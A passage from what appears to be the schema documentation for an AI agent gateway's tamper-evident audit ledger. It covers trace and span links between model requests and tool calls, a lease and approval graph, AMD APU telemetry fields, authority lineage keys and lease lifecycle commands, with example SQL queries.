tool-plane row that is not about one turn's call (§3.5 to §3.13) is a root span
of the same session trace. Per-turn `trace_id`s above still apply to
`request`/`toolcall` events. `trace_id` and `span_id` are always non-null;
`parent_span_id` is `null` only for root spans.

```sql
-- reconstruct one turn (both planes)
SELECT json_extract(data, '$.time'), json_extract(data, '$.event')
FROM events WHERE json_extract(data, '$.trace_id') = '4bf92f…' ORDER BY id;
```

### 8.1 From a prompt to the next call, by key

Within a turn every link is a key, not row order (which is ambiguous as soon
as two requests of a session overlap):

| Link | Joined by |
|---|---|
| Prompt to its requests | `trace_id`; the turn opens with `llm.turn_classified` |
| Request to the calls it asked for | `llm.request.result.tool_use_ids` |
| Call id to the tool call | `axis.toolcall.harness.tool_use_id` (`axis.outside_call.call.tool_use_id`, `axis.search.search.tool_use_id`) |
| Tool call to its result | `llm.ingress.ingress.tool_use_id` |
| Result to the request it fed | `llm.ingress.request_seq` = `llm.request.request.seq`, in the same session |
| That request to the next calls | its `result.tool_use_ids`, until the next prompt opens a new `trace_id` |

Limits: `request.seq` counts per session, so join on session and seq;
`harness.tool_use_id` comes only from clients that send it (Claude Code);
`llm.ingress` is written once per result, by the first request that carries it.
A result that steers a later turn is linked by its digest instead: `axis.taint`,
and `admission.evidence` (kind `ingress`) on the later calls (§4).
`scripts/lineage_report.mjs` checks the links of a ledger;
`scripts/trace_dag.mjs` draws them as one DAG per ledger (sessions, turns,
requests, calls, results, and each delegate call's subagent session), as a
tree, Mermaid, DOT or JSON, says how many of its edges the spans (§8.2)
confirm and which they contradict, and fails when the keys make a cycle.
It draws the session around its turns too, by key: its end, the earlier
session of the same work a resumed one continues (sessions whose
`axis.session_start` binds the same root lease, `lease_id` = `campaign_id`,
in time order), a subagent's session end as the answer that entered the
delegating turn (the delegate call's `llm.ingress`), and the effects that land
after a turn under the turn whose lease they name (`axis.project_out`, the
`axis.project_landed` of those files, an `axis.sandbox_release` that synced
files back). With `--layers work` it leaves the authority layer (§8.3) out:
approvals under their turn, a turn's `axis.turn_end` and an
`axis.authority.changed` under the turn of the lease they revoked, with the
calls refused afterwards for `lease_revoked` or `authority_changed` on those
leases, and `axis.taint` under the result whose digest it names, or the
session for project memory and skills. On a ledger written before §8.2, or by
the two-process connector, the rows are under their turn's root, so the spans
confirm few edges: that count measures the older shape, not the links.

### 8.2 The same links as spans (unified gateway)

The keys above are also written as OpenTelemetry span parents and links, so a
trace viewer shows the turn as a tree without the join: a tool call is a child
of the model call that asked for it, the usual shape of an agent's trace. A
span has one parent; every other causal edge is a link. The link types
(`gas.link.type`) are GAS's own names; no OpenTelemetry convention defines
them, and the GenAI conventions are still in development.

| Row | `parent_span_id` | `links` (`gas.link.type`) |
|---|---|---|
| `llm.request` | the turn's root span | `fed_by` each `llm.ingress` span whose result this request carried first, with `gas.tool_use_id` |
| `axis.toolcall` | the `llm.request` whose `result.tool_use_ids` named its `harness.tool_use_id`; the turn's root when none did | `asked_by` that request instead, when it is in an earlier turn's trace |
| `llm.ingress`, `llm.ingress_classified` | the `axis.toolcall` that returned the result; else the request that asked for it (a call the harness ran itself); else the turn's root | |
| `axis.outside_call`, `axis.fetch`, `axis.search`, `axis.subagent.start` | `null`: root spans of the session trace (§8) | `asked_by` the request that asked for the call |
| a subagent's `axis.session_start` | `null` | `delegated_by` the delegating session's `axis.subagent.start` span |
| `axis.session_end`, `llm.session_end` | `null` | `ends` that plane's `session_start` of the session (the stdio connector's `axis.session_end` too) |
| `axis.subagent.end` | `null` | `ends` its `axis.subagent.start`; `returned_by` the subagent's `axis.session_end` |
| `axis.project_landed` | `null` | `landed_from` the `axis.project_out` that last sent that lease's files |
| `axis.approval.{pending,decided,carried,stop}` | `null` | `for_turn` the root span of the turn it is about (its `turn`, else the current one) |
| `axis.turn_end` | the turn's root span (§3.16) | |

The delegating gateway hands that span to the subagent's gateway as a W3C
traceparent in `TRACEPARENT` (OpenTelemetry's environment carrier), read only
with `AXIS_PARENT_SESSION`. The two planes share the parents in memory, so the
two-process connector keeps every row under the turn's root, and ledgers
written before this have no links; §8.1's keys hold in both.

Not linked by span, only by key (§8.1): the session a resumed one continues
(the earlier session is in another process, so its spans are not in memory),
the rows only the broker writes (`axis.authority.changed`,
`axis.authority.carried`, `axis.approval.recorded`, `axis.approval.used`,
`axis.row.*`: no
session, no trace; they name the lease; a gateway on its own ledger, with no
broker, writes them in its place), and `axis.taint` (it names the result by digest). An effect
that lands outside GAS (a file the developer's tools change in the checkout
after `axis.project_landed`, mail an applier sends) has no row to link.

### 8.3 Layers of the record

Every event belongs to one layer (`shared/trace_layers.js`):

| Layer | What it holds | Events |
|---|---|---|
| `work` | what the agent did | `llm.*`, `axis.session_start`, `axis.session_end`, `axis.toolcall` and its intent, the outside, fetch, search, pull request, registry and subagent rows, `axis.plan`, `axis.project_*`, `axis.sandbox_*`, `axis.staging.*`, `axis.service_*`, `axis.service.intent`, `axis.workspace_seed`, `axis.harness.conversation`, `axis.harness.intent`, `axis.gateway.layout`, `claude_code.pretooluse` |
| `authority` | what it was allowed to do, and every change to that | `axis.approval.*`, `axis.authority.*`, `axis.row.*`, `axis.lineage.*`, `axis.policy*`, `axis.turn_end`, `axis.turn_lease_kept`, `axis.taint`, `axis.catalog.admit`, `axis.model_auth_denied`, `axis.session_door`, `axis.publish_grant`, `axis.ticket.checked`, `axis.receipt.redeemed`, `axis.harness.redeemed`, `axis.service.redeemed`, `axis.terminal.*`, `axis.desk_mcp`; in the graph, every lease (§8.4) and a session with no work rows (a policy probe's) |
| `ledger` | the record's own integrity | `axis.ledger.*`, `broker.*` |

A row of the authority or ledger layer may link to a work row (an approval to
its turn, a revoke's row under the turn it ended); a work row never links to
either, so the work rows alone are a whole graph. A refused call is a work row
(`axis.toolcall`, `decision` `block`), as the call it refused was work. An
event no rule names has no layer: a copy that leaves a layer out leaves it out
too (§14).

```sql
-- One session: each tool call, the request that asked for it,
-- the request its result fed, and the calls the model made next.
WITH asked AS (
  SELECT json_extract(e.data, '$.trace_id')    AS trace_id,
         json_extract(e.data, '$.request.seq') AS asked_in,
         u.value                               AS tool_use_id
  FROM events e, json_each(e.data, '$.result.tool_use_ids') u
  WHERE e.session = :session AND e.event = 'llm.request'
),
ran AS (
  SELECT json_extract(data, '$.harness.tool_use_id') AS tool_use_id,
         json_extract(data, '$.outcome')             AS outcome
  FROM events WHERE session = :session AND event = 'axis.toolcall'
),
fed AS (
  SELECT json_extract(data, '$.ingress.tool_use_id') AS tool_use_id,
         json_extract(data, '$.ingress.digest')      AS digest,
         json_extract(data, '$.ingress.taint')       AS taint,
         json_extract(data, '$.request_seq')         AS fed_into
  FROM events WHERE session = :session AND event = 'llm.ingress'
)
SELECT a.trace_id, a.asked_in, a.tool_use_id, ran.outcome,
       fed.digest, fed.taint, fed.fed_into,
       nxt.tool_use_id AS next_call
FROM asked a
LEFT JOIN ran       ON ran.tool_use_id = a.tool_use_id
LEFT JOIN fed       ON fed.tool_use_id = a.tool_use_id
LEFT JOIN asked nxt ON nxt.asked_in = fed.fed_into
ORDER BY a.asked_in, a.tool_use_id;
```

### 8.4 The graph, and what it covers

`scripts/trace_dag.mjs` draws a ledger as one graph. Its nodes, and the edges
into them:

```text
session                      (root; a subagent's session is under its delegate call)
├── memory  ─────────────▶ taint from project memory or skills       [authority]
├── opened  ─────────────▶ turn
│   ├── approval  ───────▶ pending, decided, carried, stopped        [authority]
│   ├── prompted  ───────▶ model request
│   │   └── asked  ──────▶ tool call  (a refused one says why)
│   │       ├── returned ▶ result  ── fed ──▶ the next model request
│   │       │                       └ tainted ▶ taint                [authority]
│   │       └── delegated ▶ subagent session
│   │                       └── ended ▶ its end ── answered ──▶ the delegate call's result
│   ├── sent_out  ───────▶ files sent out  ── landed ──▶ what landed in the checkout
│   ├── synced_back  ────▶ files synced back from the sandbox
│   ├── revoked  ────────▶ turn_end, authority.changed               [authority]
│   │                       └── stopped ▶ a call refused afterwards
│   └── next_turn  ──────▶ the next turn
└── ended  ──────────────▶ session end  ── continued ──▶ the session that resumes the work
```

The rest of the authority layer hangs where its keys put it, and every lease
is a node of its own:

```text
session
├── door, resume_offer, harness  ▶ session door refused, resume offered, harness redeemed
├── terminal  ───────────▶ terminal attached  ── detached ──▶ terminal detached
├── lease  ──────────────▶ the session's own lease (its axis.session_start lease_id)
└── turn
    ├── admitted, mismatch, denied, desk_mcp ▶ catalog.admit, lineage.authority_mismatch,
    │                                          model_auth_denied, desk_mcp (by trace)
    ├── lease  ──────────▶ a lease the turn held (named by its calls, requests,
    │                      results or turn_end, or minted by its catalog admission)
    │   └── child  ──────▶ a lease minted under it that no row names
    └── tool call
        └── receipt, ticket, publish ▶ receipt.redeemed (by the intent's command_id:
                                       same session, lease and seq), ticket.checked,
                                       a refused publish_grant (by command_id)
policy probe <session>   (root, after the agents' trees; not in an agent's --session or --trace cut)
└── admitted  ───────────▶ policy_probe.admitted  ── lease ──▶ the leases it minted
                                                        └── receipt ▶ a probe's receipt (no call: by lease)
policy changed           (root: of the whole ledger, not a row missing its key)
```

A lease's node comes from the authority log (`authority_log`, §17: one
hash-chained record a mint, child mint, renew that moves the epoch, revoke and
end) and `leases` (envelope, state). Its label says how it was minted (or that
it predates the log), how often it was renewed and across which epochs, and
how it ended: `revoked` (DRAINING or REVOKED), `expired`, `completed`. A row
that names a lease no turn or session holds goes under the lease's node; one
whose lease has no node, and a lease nothing places, is `loose` with no
session. The per-call renewals of `lease_commands` are not drawn: each moves
only the sliding expiry, which `axis.toolcall.intent` carries (`expiry`).

One session that loads project memory, has a turn approved, runs a call and
a subagent, lands files, syncs back, ends the turn (refusing a late call on
its lease), ends, and is resumed:

```text
session sess-1
  memory taint: project_memory (project_memory)  [authority]
  opened turn 0 WriteCapable
    approval pending  [authority]
    approval decided: approved  [authority]
    prompted request 0: claude, 1 msgs, tool_use
      asked run: bash -c make test [ok]
        returned result mcp__axis__run, 120 chars
          fed request 1: claude, 2 msgs, end_turn
      asked delegate to sess-sub ReadOnly [answered]
        delegated session sess-sub
          opened turn 0 WriteCapable
            prompted request 0: claude, 1 msgs, end_turn
          ended end of session sess-sub
            answered result mcp__axis__delegate, 120 chars
              fed -> (see request 1: claude, 2 msgs, end_turn)
        returned -> (see result mcp__axis__delegate, 120 chars)
    sent_out sent out of the work: 3 files
      landed landed in the checkout: 3 written, 0 removed, 0 kept
    synced_back synced back from the sandbox: 2 files
    revoked turn 0 ended (next_turn): 1 lease(s) revoked  [authority]
      stopped run: bash -c make test [refused: lease_revoked]
    next_turn turn 1 WriteCapable
      prompted request 2: claude, 3 msgs, tool_use
        asked -> (see run: bash -c make test [refused: lease_revoked])
  ended end of session sess-1
    continued session sess-2
      opened turn 0 WriteCapable
        prompted request 0: claude, 1 msgs, end_turn

26 nodes (4 of authority), 28 edges, acyclic
```

With `--layers work` the four `[authority]` nodes and their edges are gone
and every other edge stays (22 nodes, 23 edges).

What of an agent's lifecycle the graph holds, and how (span: linked when
written, §8.2, so the spans can confirm the edge; key: joined by lease,
digest or turn, §8.1):

| Step | In the graph | By |
|---|---|---|
| Turns, model requests, tool calls, results, a result feeding a request | yes | span |
| A subagent starting, and its answer returning | yes | span |
| A session's end | yes | span |
| A later session resuming the work | yes | key (root lease) |
| Files sent out and landed | yes | span |
| Files synced back from the sandbox | yes | key (lease) |
| A refused call, and the revoke that refused it | yes | key (lease, `block_reason`) |
| Approvals | yes | span |
| A turn's end, `axis.authority.changed`, `axis.authority.carried` | yes | key (lease, trace) |
| Taint, and memory or skills entering the session | yes | key (digest, `source_class`) |
| Receipts redeemed, tickets, refused publishes | yes | key (`command_id` through the intent, else lease) |
| Catalog admission, lineage mismatches, model-auth denials, desk MCP changes | yes | key (trace, else lease) |
| The session door, resume offers, the harness redeemed, terminal attach and detach | yes | key (session; a detach by its sandbox) |
| Policy probes, their leases and receipts | yes, as trees of their own | key (session, lease) |
| Policy changes | yes, as a root of the ledger | none needed |
| A lease minted, renewed (epoch), revoked, expired or completed | yes, one node a lease, read from `authority_log` and `leases`, not written again as events | key (lease, parent lease) |
| Per-call lease renewals | no: in `lease_commands` (§12); each moves only the sliding expiry, on `axis.toolcall.intent` | |

---

## 9. Device telemetry (local AMD APU)

```
amdgpu sysfs → sampleGpu() → llm.request.gpu (per local call, events)
                           → device_samples.gpu_*  (every interval, own chain)
amdgpu gpu_metrics (APU)   → device_samples.npu_*, cpu_power_w, cpu_mhz, throttle
k10temp, /proc, statfs     → device_samples.cpu_temp_c, cpu_busy_percent, mem_*, disk_*, uptime_s
amdgpu ras/, PCIe AER      → device_samples.gpu_ras_*, gpu_aer_*
Lemonade / router /health  → device_samples.lemonade_*, router_*
```

### 9.1 Source

GPU counters come from `sampleGpu()` (`gateway/inference_plane/gpu.js`):
amdgpu **sysfs** under the card's `/sys/class/drm/cardN/device` (vendor
`0x1002`). NPU, CPU power, CPU clock, and throttle come from the
same card's `gpu_metrics` (`gpu_metrics.js`). Node counters, including CPU
temperature (`k10temp`), come from `/proc`, hwmon and statfs
(`host_metrics.js`). No ROCm, no root. An unreadable counter is `null`.
`GPU_TELEMETRY=off` stops every amdgpu read; the node counters are still
sampled.

| Field | Source (hwmon label on Strix Halo) |
|-------|-----------------------------------|
| `busy_percent` | `gpu_busy_percent` |
| `vram_*_bytes` / `gtt_*_bytes` | `mem_info_vram_*` / `mem_info_gtt_*` |
| `power_w` | `hwmon/power1_average` (`PPT`), µW ÷ 1e6 |
| `temp_c` | `hwmon/temp1_input` (`edge`), m°C ÷ 1000 |
| `sclk_mhz` | `hwmon/freq1_input` (`sclk`), Hz ÷ 1e6 |
| `throttle`, `npu_*`, `cpu_power_w`, `cpu_mhz` | `gpu_metrics`, APU layout (format 3.0) only |
| `cpu_temp_c` | `k10temp` hwmon `temp1_input` (Tctl); else the hottest `gpu_metrics` core temperature |
| `cpu_busy_percent` | `/proc/stat` |
| `mem_*_bytes` | `/proc/meminfo` |
| `disk_*_bytes` | statfs of the ledger's directory |
| `uptime_s` | `/proc/uptime` |
| `gpu_ras_ue` / `gpu_ras_ce` | sum of `ras/<block>_err_count` (`ue:` / `ce:`) over IP blocks; only where amdgpu RAS is enabled |
| `gpu_aer_cor` / `gpu_aer_nonfatal` / `gpu_aer_fatal` | `TOTAL_ERR_*` in the card's `aer_dev_correctable` / `aer_dev_nonfatal` / `aer_dev_fatal` |
| `lemonade_*` | `GET <LEMON_UPSTREAM>/api/v1/health` (`model_loaded`) |
| `router_*` | `GET <SEMANTIC_ROUTER_URL>/health`, only with `LEMON_ROUTER=on` |

**On an APU:** `power_w` is APU **package** power (GFX + CPU + SoC);
`cpu_power_w` is the CPU cores' share of it. Model weights live in **GTT**
(shared memory); VRAM is the BIOS carve-out. `busy_percent` covers the whole
GPU.

### 9.2 `llm.request.gpu`

Local tier only; `null` on frontier. Sampled before the call and after it ends.
The parent `llm.request` join keys are §6.2. On the unified daemon the turn
child is minted at classify, so this block is attributed to **this turn's** lease.

```json
"gpu": { "busy_percent": 99, "busy_percent_avg": 99,
         "vram_used_bytes": 389914624, "vram_total_bytes": 536870912,
         "gtt_used_bytes": 44854669312, "gtt_total_bytes": 101139496960,
         "power_w": 84.07, "power_avg_w": 84.076, "energy_joules": 526.06,
         "energy_kind": "estimated",
         "temp_c": 46, "sclk_mhz": 2887 }
```

| Field | Type | Description |
|-------|------|-------------|
| `busy_percent` / `busy_percent_avg` | integer \| null | % at end / mean of start and end |
| `vram_used_bytes` / `vram_total_bytes` | integer \| null | VRAM at end, bytes |
| `gtt_used_bytes` / `gtt_total_bytes` | integer \| null | GTT at end, bytes |
| `power_w` / `power_avg_w` | number \| null | W at end / mean of start and end |
| `energy_joules` | number \| null | J, `power_avg_w × duration` |
| `energy_kind` | string \| null | `estimated` when `energy_joules` is present (avg power × duration, not a meter). No price-catalog dollars. |
| `temp_c` | number \| null | °C at end |
| `sclk_mhz` | integer \| null | GFX clock at end |

### 9.3 `device_samples`

One row per `DEVICE_SAMPLE_INTERVAL_MS` from the unified gateway, call or no call,
appended by the ledger sink: the whole node at that tick. The node service
(`gateway/device_daemon.js`, installed by `platforms/halo/install_service.sh`)
writes the same rows into the same ledger (through the broker, with
`GAS_BROKER_SOCKET`) while no gateway runs, with `source=service` and no lease
attribution. While both run, the node is sampled twice: a node-level series or
energy total uses one `source` (`service` when installed). A ledger table, not
events, and **not** on the authority graph: a sample does not mint, bind, or
attest a lease. A column whose source is missing on this node is NULL (no
AMD GPU: `gpu_*`; no APU `gpu_metrics`: `npu_*`, `cpu_power_w`, `cpu_mhz`,
`throttle`; no `k10temp` and no core temperature: `cpu_temp_c`).

The table is an append-only chain: `data` holds every column as JSON, and its
`prev_hash` is sha256 of the previous row's `data` (genesis `null`), as in
`events`. A lost sample is logged and skipped; it does not turn the sink's
`ok()` false.

`lease_id`, `campaign_id`, and `user` are attribution, written into `data`
(so the chain covers them) and copied to indexed columns, the same rule as
`events.campaign_id` / `events.lease_id` (§10). When a lease is bound, each
tick copies `lease_id` (the acting turn child) and `user` from identity. On
the unified daemon that child is minted at classify, before inference, so
samples during a turn match that turn's `llm.request` and `axis.toolcall`.
Idle ticks after bind keep that child until the next classify; still
attribution, not a grant.
`campaign_id` is derived from the lease row (root `lease_id`), never from
`AXIS_CAMPAIGN_ID`. Unbound ticks (idle before session start, standalone
proxy) leave `lease_id` / `campaign_id` NULL; `user` may still be present.
Per-call / per-turn energy is `llm.request.gpu` (§9.2), which carries the same
join keys on the event once bound.

| Field | Type | Description |
|-------|------|-------------|
| `time` | number | epoch s |
| `device_id` | string \| null | `identity.device_id` |
| `interval_s` | number | sampling interval in force |
| `source` | string \| null | `gateway` (unified gateway) or `service` (node service); NULL on rows written before the column existed |
| `gpu_busy_percent`, `gpu_vram_*`, `gpu_gtt_*`, `gpu_power_w`, `gpu_temp_c`, `gpu_sclk_mhz` | as §9.2 | at sample time |
| `throttle` | string \| null | reasons throttled since the previous row (on an APU, package-wide: power limits and CPU/GPU/SoC temperature), comma-separated (`prochot`, `spl`, `fppt`, `sppt`, `thm_core`, `thm_gfx`, `thm_soc`); `""` none; `null` on the first row or without `gpu_metrics` |
| `npu_busy_percent` | integer \| null | NPU busy %, mean over NPU columns |
| `npu_power_w` | number \| null | NPU power, W |
| `cpu_busy_percent` | integer \| null | share of CPU time not idle since the previous row (OTel `system.cpu.utilization`); `null` on the first row |
| `cpu_power_w` | number \| null | CPU cores' power, W |
| `cpu_temp_c` | number \| null | CPU temperature (Tctl), °C |
| `cpu_mhz` | integer \| null | mean CPU core clock, MHz |
| `mem_used_bytes` / `mem_total_bytes` | integer \| null | system memory; used = total − available |
| `disk_used_bytes` / `disk_total_bytes` | integer \| null | filesystem holding `AUDIT_DB` |
| `uptime_s` | integer \| null | seconds since boot |
| `gpu_ras_ue` / `gpu_ras_ce` | integer \| null | uncorrectable / correctable GPU RAS errors, total since the driver loaded; NULL without RAS (most APUs) |
| `gpu_aer_cor` / `gpu_aer_nonfatal` / `gpu_aer_fatal` | integer \| null | PCIe AER errors reported by the GPU, total since boot; NULL without AER |
| `lemonade_up` | integer \| null | `1` the local runtime answered its health check this tick, `0` it did not (refused, timeout, non-2xx); NULL with `RUNTIME_HEALTH=off` |
| `lemonade_ms` | number \| null | health check latency, ms; NULL when down |
| `lemonade_model` | string \| null | `model_loaded` from the health answer; NULL when none is loaded |
| `router_up` / `router_ms` | integer / number \| null | the same for the semantic router; NULL when `LEMON_ROUTER` is not `on` (not configured is not down) |
| `defenseclaw_up` / `defenseclaw_ms` | integer / number \| null | the same for DefenseClaw (`GET <DEFENSECLAW_URL>/health`); NULL when `DEFENSECLAW_CONSULT` is not `enforce` |
| `lease_id` | string \| null | attribution (this turn's child once classified; NULL if unbound) |
| `campaign_id` | string \| null | attribution (root `lease_id`); NULL if unbound or the lease row is missing |
| `user` | string \| null | attribution (`identity.user` at this tick) |

Report and chain check: `AUDIT_DB=… node scripts/device_samples_report.mjs [minutes]`.

### 9.4 Configuration

| Var | Default | Meaning |
|-----|---------|---------|
| `GPU_TELEMETRY` | `on` | `off` drops `llm.request.gpu` and every amdgpu read in `device_samples` (`gpu_*`, `npu_*`, `cpu_power_w`, `cpu_mhz`, `throttle` are NULL) |
| `DEVICE_SAMPLE_INTERVAL_MS` | `30000` | `device_samples` interval; `0` disables the sampler |
| `GPU_SYSFS_PATH` | auto | pin the card `device/` dir |
| `RUNTIME_HEALTH` | `on` | `off`: no health checks; `lemonade_*` and `router_*` are NULL |
| `LEMONADE_HEALTH_URL` | `<LEMON_UPSTREAM>/api/v1/health` | Lemonade health URL |
| `RUNTIME_HEALTH_TIMEOUT_MS` | `2000` | per health check; a check still out at the next tick skips that tick |

### 9.5 SQL queries

```sql
-- GPU energy and output tokens per tier
SELECT json_extract(data, '$.routing.tier'),
       SUM(json_extract(data, '$.gpu.energy_joules')),
       SUM(json_extract(data, '$.result.completion_tokens'))
FROM events WHERE event='llm.request' GROUP BY 1;

-- node per minute, last hour
SELECT CAST(time/60 AS INTEGER)*60, AVG(gpu_busy_percent), AVG(cpu_busy_percent),
       AVG(npu_busy_percent), AVG(gpu_power_w), MAX(gpu_temp_c), MAX(cpu_temp_c)
FROM device_samples WHERE time > strftime('%s','now') - 3600 GROUP BY 1;

-- package energy over a window (J)
SELECT SUM(gpu_power_w * interval_s) FROM device_samples WHERE time BETWEEN :t0 AND :t1;

-- utilization per campaign / lease / user (attribution, not a grant)
SELECT campaign_id, lease_id, user,
       AVG(gpu_busy_percent), AVG(cpu_busy_percent), SUM(gpu_power_w * interval_s)
FROM device_samples WHERE campaign_id IS NOT NULL GROUP BY 1, 2, 3;
```

---

*Source: `stack/gateway/tool_plane/sqlite_events.js` (tool plane),
`stack/gateway/tool_plane/disposition.js` (`admission.*` + joint table),
`stack/gateway/inference_plane/sqlite_events.js` (inference plane),
`stack/gateway/inference_plane/gpu.js` (GPU counters, `llm.request.gpu`),
`stack/gateway/inference_plane/device_sampler.js` + `gpu_metrics.js` + `host_metrics.js` + `stack/shared/device_samples.js` (`device_samples`),
`stack/shared/identity_utils.js` (identity),
`stack/shared/lineage.js` / `stack/shared/sqlite_sink.js` (D1 references + prev_hash),
`stack/shared/lease_authority.js` (D3 lease graph),
`stack/shared/state_namespace.js` (M1 lease workspace + envelopes),
`stack/scripts/two_tree_poster.mjs` (D4 poster harness),
`stack/scripts/state_isolation_demo.mjs` (M1 isolation demo),
`stack/scripts/policy_digest_demo.mjs` (H0.1 agreed-digest door).*

---

## 10. Authority lineage (schema 1.1)

D1 froze **identity and authority references**. Those identifiers do not change
on 1.2. Classification (`admission.*`, `outcome`, `block_reason`) is §4 / §11.

**On every `axis.toolcall`:** `campaign_id`, `node_id`, `parent_node_id` (null at a
root), `lease_id`, `lease_epoch`, `actor`, `principal`. A toolcall must not omit
`lease_id` (including `mcp_probe`). D1 stamps `actor` and `principal` with the same
value; they remain two fields. `campaign_id` equals the **root** `lease_id`.

The broker **derives** `campaign_id` from the presented `lease_id` (the lease
row's `campaign_id`, written at mint as the root id and never updated).
`AXIS_CAMPAIGN_ID` is a claim to check, not a field to store. A child may omit
the claim. Divergence is `axis.lineage.campaign_mismatch` (§3.3.1). If the
presented id is not in `leases`, the refuse is `unknown_lease` and
`campaign_id` is NULL — there is no root to derive, so this is not a mismatch.

On the unified daemon, `commitTurnChild` runs at classify (before route/upstream),
so `llm.request`, device samples, and `axis.toolcall` share **this turn's**
child. `run` mints only if that turn has no child yet (classify off or failed).

**On `axis.session_start` / `axis.session_end`:** the same §10 fields, once a
lease is bound, so a campaign query includes the bookends.

**Lease row** (`leases` table, same `AUDIT_DB`): `lease_id`, `parent_lease_id`,
`campaign_id` (root `lease_id`, derived at mint, never updated),
`lease_epoch`, `state` (`ACTIVE` \| `DRAINING` \| `REVOKED` \| `COMPLETING` \|
`COMPLETED` \| `EXPIRED`), `expiry` (epoch seconds: the root's is now + TTL,
slid by each admitted call; a child's is never later than its parent's), and
`plan_digest`, the approved plan the lease acts under (§3.9; its children
inherit it, `null` otherwise). Reserved null `scope` / `budget` / `depth`.
(`lease_id`, `lease_epoch`) is the authority snapshot later evidence and hardware
attestation attach to — not the toolcall. `state` lives on the lease row, not on
every `axis.toolcall`. The parent chain is the ground truth; `campaign_id` is
the join key. Drift vs the walk is a reconciliation failure, not a second
source of authority.

**Derived attribution columns** (same rule everywhere they appear): indexed
join, not evidence. Do not `json_extract` on the hot path. Do not rewrite
historical `data` (that would break `prev_hash`). The columns are **not** in
the tamper-evident chain (`prev_hash` hashes `data`). Verification and
attestation re-read `data` (or walk `leases.parent_lease_id`).

| Table | Columns | Source of the copy |
|-------|---------|--------------------|
| `events` | `campaign_id`, `lease_id` | taken from the event JSON |
| `authority_history` | `campaign_id` | join copy; evidence is `data` |
| STATE (`lease_commands`, `handles`, `envelopes`, `publish_grants`, `publish_exports`) | `campaign_id` | derived at write from the lease row; backfilled on open |
| `device_samples` | `lease_id`, `campaign_id`, `user` | taken from the row's `data`, written at the tick |

Device ticks still do not mint or attest a lease. Ticks before bind
(and the standalone proxy) stay NULL. After bind they carry the
currently bound lease: the root until the first classify, then this
turn's child, including idle time until the next classify. That is
correlation, not authority.
Per-task GPU energy is `llm.request` (`gpu` + `attributes."axis.turn"`), which
uses the event indexes once a lease is bound.

Open migrates NULL `events.campaign_id` / `events.lease_id` from
`json_extract(data, …)` once, without touching `data`. Pre-lineage rows
(old session bookends with no field in JSON) stay NULL.

**Join story (why these keys exist, Halo):** [`CAMPAIGN_JOIN.md`](./CAMPAIGN_JOIN.md).

**Join keys (do not collapse):**

| Key | Meaning |
|-----|---------|
| `campaign_id` | Whole piece of work (root `lease_id`) |
| `lease_id` | Acting lease on this row. On `axis.toolcall` and `llm.request`: whose authority ran (this turn's child on the unified daemon). On `device_samples`: attribution only — the lease bound at the tick, not a grant. |
| `trace_id` | One user turn, both planes (§8) |
| `tool_use_id` | One tool call: the request that asked for it, the call, its result (§8.1) |
| `request_seq` | On `llm.ingress`: the request (`request.seq`) a result fed (§8.1) |
| `command_id` | One apply-once action |
| `handle_id` | One accepted run |
| `parent_lease_id` | On session rows: the lease the session's lease was minted under (§3.1) |
| `harness.conversation_id` | The harness conversation, bound to the work (§3.8) |
| `harness.agent_id` | The harness install a user acted through (§4) |
| `identity.session` | One gateway session, not a capability |

Several leases share a session. A campaign outlives a session, and so may its
conversation.

**Lineages**

| Lineage | Fields | Answers |
|---------|--------|---------|
| Tracing (OTEL) | `trace_id`, `span_id`, `parent_span_id` | What operation caused this operation? |
| Call | `result.tool_use_ids`, `tool_use_id`, `request_seq` | Which request asked for this call, and which request did its result feed? |
| Node | `node_id`, `parent_node_id` | Who delegated to whom? |
| Lease | `lease_id`, `parent_lease_id` | Whose authority was used, and (from D3) why revocation cascades? |

`identity.session` still only **joins** rows. It is not a capability.

```sql
-- this tree vs a sibling (D4 shape)
WITH RECURSIVE tree(lease_id) AS (
  SELECT lease_id FROM leases WHERE lease_id = :root
  UNION ALL
  SELECT l.lease_id FROM leases l JOIN tree t ON l.parent_lease_id = t.lease_id
)
SELECT * FROM tree;

-- campaign_id must match the walk (reconciliation; mint writes, never updates)
WITH RECURSIVE walk(lease_id, root) AS (
  SELECT lease_id, lease_id FROM leases WHERE parent_lease_id IS NULL
  UNION ALL
  SELECT l.lease_id, w.root FROM leases l JOIN walk w ON l.parent_lease_id = w.lease_id
)
SELECT l.lease_id FROM leases l JOIN walk w ON w.lease_id = l.lease_id
WHERE l.campaign_id IS NOT w.root;
```

---

## 11. Classification (schema 1.2)

D2 adds meaning on the D1 identifiers. It does not rename them. It adds
nothing to `evidence[]`. It does not emit Merkle/SNP/PCR/signatures. H0.1 may
put a software `policy_digest` on `session_start`; that is not a PCR quote and
does not bump schema. Lease lifecycle is §12.

`decision` is not a cross-plane field. Filter on `event`:

| `event` | `decision` means | Values |
|---------|------------------|--------|
| `axis.toolcall` | was execution admitted? | `allow` \| `block` |
| `axis.toolcall.admission.decision` | pre-exec policy object | `admit` \| `refuse` \| `require_approval` |
| `llm.request` | HTTP / proxy disposition | `allow` \| `unknown` \| `block` \| `refused` |

---

## 12. Lease lifecycle (D3)

The lease row is the runtime authority graph. D3 does not reshape `admission.*`.
A failed renew uses the existing refuse: `admission.decision=refuse`,
`reason=lease_revoked`. Store unreachable uses `audit_unavailable`, never
`lease_revoked`.

**Commands** (apply-once on `lease_commands.command_id`; not on `axis.toolcall`):
`mint`, `renew`, `authority_change`, `revoke`, `complete_drain`.

- `renew` / `authority_change` CAS on `expected_epoch`.
- `authority_change` bumps `lease_epoch`. `revoke` does not. A `mint` with
  `succeeds` (another lease of the same work, replaced because its authority
  changed) starts at that lease's `lease_epoch` + 1, else at 1.
- A renew succeeds only if every lease above is `ACTIVE` or `COMPLETING`; a mint
  only if every one is `ACTIVE`. Either is refused with more than 32 leases above.
  A refused renew's `lease_commands` row carries the state and epoch of the lease
  that asked, not of the stopped one.
- `revoke(L2)` → L2 `DRAINING`; L3 next renew refuses; new mint under L2 refuses;
  sibling L4 continues. The ledger kills no in-flight AXIS call N; the
  gateway's watcher does, when the revoke is a stop (Running calls, below).
- `complete_drain` is explicit `DRAINING` → `REVOKED`. D3 does not infer AXIS exit.
- Same `command_id` returns the first result. Same `command_id`, different parent
  → fail-closed. Same `lease_id`, different `command_id` is not mint idempotency.
- D2 `leases` rows with no command log are adopted as `mint:<lease_id>` so the
  first D3 renew replays instead of treating the row as a mint conflict.

**How a lease ends** (the `command_id` of its `revoke`). A lease ends as work
ends with its turn (`turn-end:<id>`, or `turn-over:<id>` when the turn was
simply over), when the writer revokes it because what
is in force no longer grants it (`revoke:authority:<id>`), when it is
replaced (`replaced:<id>`, counted only once a mint that `succeeds` it is in
